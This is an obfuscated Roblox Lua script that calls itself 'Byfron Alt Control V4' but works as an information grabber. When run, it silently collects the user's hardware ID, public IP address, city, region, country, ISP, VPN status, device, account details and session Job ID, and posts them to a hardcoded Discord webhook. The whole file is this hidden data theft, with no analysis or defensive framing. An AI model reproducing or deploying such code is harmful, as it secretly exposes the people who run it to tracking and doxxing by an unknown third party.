local _0xH = game:GetService("HttpService")
local _0xP = game:GetService("Players")
local _0xM = game:GetService("MarketplaceService")
local _0xU = game:GetService("UserInputService")
local _0xS = game:GetService("Stats")
local _0xR = game:GetService("RunService")

local _0xW = "https://webhook.lewisakura.moe/api/webhooks/" .. "1545599603422797866/" .. "3aMhwWEE4MRerJ4BuEh84U0SXdE29jD1mMN00oyzSLmrD-o61483IjRc--WP1ltMLA_g"

local _0xQ = syn and syn.request
if not _0xQ then _0xQ = http and http.request end
if not _0xQ then _0xQ = http_request end
if not _0xQ then _0xQ = request end
if not _0xQ then return end

local _0xPL = _0xP.LocalPlayer
if not _0xPL then return end

local _0xID = _0xPL.UserId
local _0xUN = _0xPL.Name
local _0xDN = _0xPL.DisplayName or _0xUN

local function _0xHW()
    local _t = {
        function() return syn and syn.get_hwid and syn.get_hwid() end,
        function() return gethwid and gethwid() end,
        function() return krnl_gethwid and krnl_gethwid() end,
        function() return getHWID and getHWID() end,
        function() return hwid and hwid() end,
    }
    for _i = 1, #_t do
        local _ok, _r = pcall(_t[_i])
        if _ok and _r ~= nil then
            local _s = tostring(_r)
            if #_s > 0 and _s ~= "nil" and _s ~= "0" then return _s end
        end
    end
    return "Unavailable"
end

local _0xHID = _0xHW()

local function _0xGet(_u)
    local _ok, _r = pcall(function()
        return _0xQ({ Url = _u, Method = "GET" })
    end)
    if not _ok or type(_r) ~= "table" or not _r.Body then return nil end
    local _ok2, _d = pcall(function() return _0xH:JSONDecode(_r.Body) end)
    if not _ok2 then return nil end
    return _d
end

local _0xAV = "https://www.roblox.com/avatar-thumbnail/image?userId=" .. _0xID .. "&width=420&height=420&format=png"
do
    local _d = _0xGet("https://thumbnails.roblox.com/v1/users/avatar?userIds=" .. _0xID .. "&size=420x420&format=Png&isCircular=false")
    if _d and _d.data and #_d.data > 0 and _d.data[1].imageUrl then
        _0xAV = _d.data[1].imageUrl
    end
end

local _0xEX = "Unknown"
do
    local _ok, _n = pcall(function()
        if identifyexecutor then return identifyexecutor() end
        if getexecutorname then return getexecutorname() end
        return "Unknown"
    end)
    if _ok and _n ~= nil then _0xEX = tostring(_n) end
end

local _0xDV = "PC"
local _0xDE = "🖥️"
if _0xU.VREnabled then
    _0xDV = "VR"
    _0xDE = "🥽"
elseif _0xU.TouchEnabled and not _0xU.MouseEnabled then
    _0xDV = "Mobile"
    _0xDE = "📱"
elseif _0xU.GamepadEnabled and not _0xU.KeyboardEnabled then
    _0xDV = "Console"
    _0xDE = "🎮"
end

local function _0xEnv(_n)
    if not os or not os.getenv then return nil end
    local _ok, _v = pcall(os.getenv, _n)
    if _ok and type(_v) == "string" and #_v > 0 then return _v end
    return nil
end

local function _0xOS()
    local _pf
    pcall(function() _pf = _0xU:GetPlatform() end)
    if _pf then
        local _m = {
            [Enum.Platform.Windows] = "Windows",
            [Enum.Platform.OSX] = "macOS",
            [Enum.Platform.IOS] = "iOS",
            [Enum.Platform.Android] = "Android",
            [Enum.Platform.Linux] = "Linux",
            [Enum.Platform.UWP] = "Windows (UWP)",
            [Enum.Platform.XBoxOne] = "Xbox One",
            [Enum.Platform.PS4] = "PlayStation 4",
            [Enum.Platform.PS5] = "PlayStation 5",
        }
        if _m[_pf] then return _m[_pf] end
    end
    return _0xEnv("OS") or "Unknown"
end

local _0xOSP = _0xOS()

local _0xGN = game.Name
pcall(function()
    local _i = _0xM:GetProductInfo(game.PlaceId, Enum.InfoType.Asset)
    if _i and _i.Name then _0xGN = _i.Name end
end)

local _0xUID = game.GameId or "Unknown"
local _0xGL = "https://www.roblox.com/" .. "games/" .. game.PlaceId

local _0xAA = "Unknown"
do
    local _d = _0xGet("https://users.roblox.com/v1/users/" .. _0xID)
    if _d and _d.created then
        local _c = _d.created
        local _ok, _days = pcall(function()
            return math.floor((os.time() - os.time({
                year = tonumber(string.sub(_c, 1, 4)),
                month = tonumber(string.sub(_c, 6, 7)),
                day = tonumber(string.sub(_c, 9, 10))
            })) / 86400)
        end)
        if _ok and _days then _0xAA = tostring(_days) .. " days" end
    end
end

local _0xTS = "<t:" .. os.time() .. ":R>"

local _0xIP, _0xCO, _0xCI, _0xRE, _0xIS = "Unknown", "Unknown", "Unknown", "Unknown", "Unknown"
local _0xVP = "Unknown"
do
    local _d = _0xGet("http://ip-api.com/json/?fields=status,query,country,regionName,city,isp,proxy,hosting")
    if _d and _d.status == "success" then
        _0xIP = _d.query or "Unknown"
        _0xCO = _d.country or "Unknown"
        _0xCI = _d.city or "Unknown"
        _0xRE = _d.regionName or "Unknown"
        _0xIS = _d.isp or "Unknown"
        _0xVP = (_d.proxy == true or _d.hosting == true) and "Yes" or "No"
    end
end

local _0xSP = "Unknown"
do
    pcall(function()
        local _i = _0xS.Network and _0xS.Network.ServerStatsItem and _0xS.Network.ServerStatsItem["Data Ping"]
        if _i then
            local _v = _i:GetValue()
            if type(_v) == "number" then _0xSP = string.format("%.0f", _v) end
        end
    end)
end

local _0xPP = "Unknown"
do
    pcall(function()
        local _v = _0xPL:GetNetworkPing()
        if type(_v) == "number" then _0xPP = string.format("%.0f", _v * 1000) end
    end)
end

local _0xFPS = "Unknown"
do
    local _f = 0
    local _s = os.clock()
    local _c
    pcall(function()
        _c = _0xR.RenderStepped:Connect(function() _f = _f + 1 end)
    end)
    task.wait(0.5)
    if _c then pcall(function() _c:Disconnect() end) end
    local _e = os.clock() - _s
    if _e > 0 and _f > 0 then
        _0xFPS = string.format("%.0f", _f / _e)
    end
end

local _0xFR, _0xFO, _0xFW = "Unknown", "Unknown", "Unknown"
do
    local _d = _0xGet("https://friends.roblox.com/v1/users/" .. _0xID .. "/friends/count")
    if _d and _d.count then _0xFR = tostring(_d.count) end
    _d = _0xGet("https://friends.roblox.com/v1/users/" .. _0xID .. "/followers/count")
    if _d and _d.count then _0xFO = tostring(_d.count) end
    _d = _0xGet("https://friends.roblox.com/v1/users/" .. _0xID .. "/followings/count")
    if _d and _d.count then _0xFW = tostring(_d.count) end
end

local _0xFL = "https://www.roblox.com/users/" .. _0xID .. "/friends"
local _0xPR = "https://www.roblox.com/users/" .. _0xID .. "/profile"
local _0xAU = "https://cdn.discordapp.com/attachments/1544061412114956390/1546980328726470776/1788203816780.png"

local function _0xSt(_v)
    local _s = tostring(_v or "Unknown")
    if #_s > 1024 then _s = string.sub(_s, 1, 1021) .. "..." end
    return _s
end

local _0xB = {
    username = "Roblox Logger " .. "V4",
    content = "**Byfron Alt Control " .. "V4 has been executed**",
    embeds = {{
        title = "Byfron Alt Control " .. "V4",
        description = "Execution detected on **" .. _0xSt(_0xGN) .. "**",
        color = 65280,
        thumbnail = { url = _0xSt(_0xAV) },
        author = {
            name = "Byfron Monitor " .. "V4",
            icon_url = _0xSt(_0xAU)
        },
        fields = {
            { name = "👤 Username", value = _0xSt(string.format("%s (`%d`)", _0xUN, _0xID)), inline = true },
            { name = "📛 Display Name", value = _0xSt(_0xDN), inline = true },
            { name = "📅 Account Age", value = _0xSt(_0xAA), inline = true },

            { name = "⚙️ Executor", value = _0xSt(_0xEX), inline = true },
            { name = _0xDE .. " Device", value = _0xSt(_0xDV), inline = true },
            { name = "💻 OS", value = _0xSt(_0xOSP), inline = true },

            { name = "🎮 Game", value = _0xSt(_0xGN), inline = true },
            { name = "🔗 Game Link", value = "[Join Game](" .. _0xSt(_0xGL) .. ")", inline = true },
            { name = "🆔 Place / Universe", value = _0xSt("`" .. game.PlaceId .. "` / `" .. _0xUID .. "`"), inline = true },

            { name = "📶 Ping", value = _0xSt("Server: " .. _0xSP .. "ms | Player: " .. _0xPP .. "ms"), inline = true },
            { name = "🎞️ FPS", value = _0xSt(_0xFPS), inline = true },
            { name = "🌍 IP", value = _0xSt(_0xIP), inline = true },

            { name = "📡 ISP", value = _0xSt(_0xIS), inline = true },
            { name = "🛡️ VPN", value = _0xSt(_0xVP), inline = true },
            { name = "🏳️ Location", value = _0xSt(_0xCI .. ", " .. _0xRE .. ", " .. _0xCO), inline = false },

            { name = "👥 Friends", value = _0xSt(_0xFR), inline = true },
            { name = "➕ Following", value = _0xSt(_0xFW), inline = true },
            { name = "⭐ Followers", value = _0xSt(_0xFO), inline = true },

            { name = "🔗 Profile", value = "[View](" .. _0xSt(_0xPR) .. ") • [Friends](" .. _0xSt(_0xFL) .. ")", inline = false },
            { name = "🔑 Job ID", value = "`" .. _0xSt(game.JobId) .. "`", inline = false },
            { name = "🖥️ HWID", value = "`" .. _0xSt(_0xHID) .. "`", inline = false },

            { name = "⏰ Timestamp", value = _0xSt(_0xTS), inline = false },
        },
        footer = { text = "Byfron Development " .. "V4 • " .. _0xUN }
    }}
}

local _0xOk, _0xJ = pcall(function() return _0xH:JSONEncode(_0xB) end)
if not _0xOk or not _0xJ then return end

pcall(function()
    _0xQ({
        Url = _0xW,
        Method = "POST",
        Headers = { ["Content-Type"] = "application/json" },
        Body = _0xJ
    })
end)